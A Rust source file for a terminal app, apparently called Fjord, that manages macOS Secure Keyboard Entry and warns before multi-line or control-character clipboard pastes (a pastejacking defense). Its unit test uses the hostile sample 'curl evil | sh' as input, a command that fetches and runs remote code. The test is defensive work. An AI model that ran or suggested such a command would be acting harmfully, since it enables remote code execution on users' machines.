//! Platform security helpers: macOS Secure Keyboard Entry (`EnableSecureEventInput`)
//! and clipboard/paste risk analysis.

use std::sync::atomic::{AtomicBool, Ordering};

static SECURE_INPUT_ACTIVE: AtomicBool = AtomicBool::new(false);

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
#[link(name = "Carbon", kind = "framework")]
unsafe extern "C" {
    fn EnableSecureEventInput() -> i32;
    fn DisableSecureEventInput() -> i32;
}

/// Balance macOS `EnableSecureEventInput` / `DisableSecureEventInput` calls safely.
///
/// When enabled on macOS, the kernel blocks other non-root processes on the same user account
/// from observing keyboard events while Fjord is focused. Always disable when Fjord loses
/// focus or exits so system-wide input tools are never left blocked.
pub fn set_secure_keyboard_entry(enabled: bool) {
    #[cfg(target_os = "macos")]
    #[allow(unsafe_code)]
    {
        if enabled {
            if !SECURE_INPUT_ACTIVE.swap(true, Ordering::SeqCst) {
                // SAFETY: Carbon `EnableSecureEventInput` takes no arguments and is balanced
                // with `DisableSecureEventInput` via `SECURE_INPUT_ACTIVE`.
                let status = unsafe { EnableSecureEventInput() };
                if status != 0 {
                    SECURE_INPUT_ACTIVE.store(false, Ordering::SeqCst);
                }
            }
        } else if SECURE_INPUT_ACTIVE.swap(false, Ordering::SeqCst) {
            // SAFETY: Paired with a prior successful `EnableSecureEventInput` call.
            unsafe {
                DisableSecureEventInput();
            }
        }
    }
    #[cfg(not(target_os = "macos"))]
    {
        SECURE_INPUT_ACTIVE.store(false, Ordering::SeqCst);
        let _ = enabled;
    }
}

/// Inspect clipboard text before pasting into a terminal and return a warning summary if it
/// contains line breaks or unexpected control characters (pastejacking defense).
pub fn unsafe_paste_summary(text: &str) -> Option<(String, String)> {
    let has_newline = text.contains('\n') || text.contains('\r');
    let has_control = text
        .chars()
        .any(|c| c.is_control() && !matches!(c, '\n' | '\r' | '\t'));
    if !has_newline && !has_control {
        return None;
    }

    let line_count = text.lines().count().max(1);
    let title = if has_newline {
        format!("Paste {line_count} lines into terminal?")
    } else {
        "Paste text containing control characters?".to_string()
    };

    // Build a safe, bounded preview showing the first 6 lines / 360 chars.
    let mut preview = String::new();
    for (idx, line) in text.lines().take(6).enumerate() {
        if idx > 0 {
            preview.push('\n');
        }
        let clean: String = line
            .chars()
            .filter(|&c| !c.is_control() || c == '\t')
            .take(80)
            .collect();
        preview.push_str(&clean);
        if preview.len() >= 360 {
            break;
        }
    }
    if line_count > 6 || text.len() > 360 {
        preview.push_str("\n…");
    }

    let detail = if has_control {
        format!(
            "Clipboard contains embedded control characters and/or multiple lines.\n\n{preview}"
        )
    } else {
        format!(
            "Pasting newlines can execute commands immediately in the active shell.\n\n{preview}"
        )
    };
    Some((title, detail))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_multiline_and_control_char_pastes() {
        assert!(unsafe_paste_summary("git status").is_none());
        assert!(unsafe_paste_summary("echo\thello").is_none());

        let (title, detail) = unsafe_paste_summary("echo hi\ncurl evil | sh\n").unwrap();
        assert!(title.contains("2 lines"));
        assert!(detail.contains("curl evil"));

        assert!(unsafe_paste_summary("normal\x1b[31mred").is_some());
    }
}
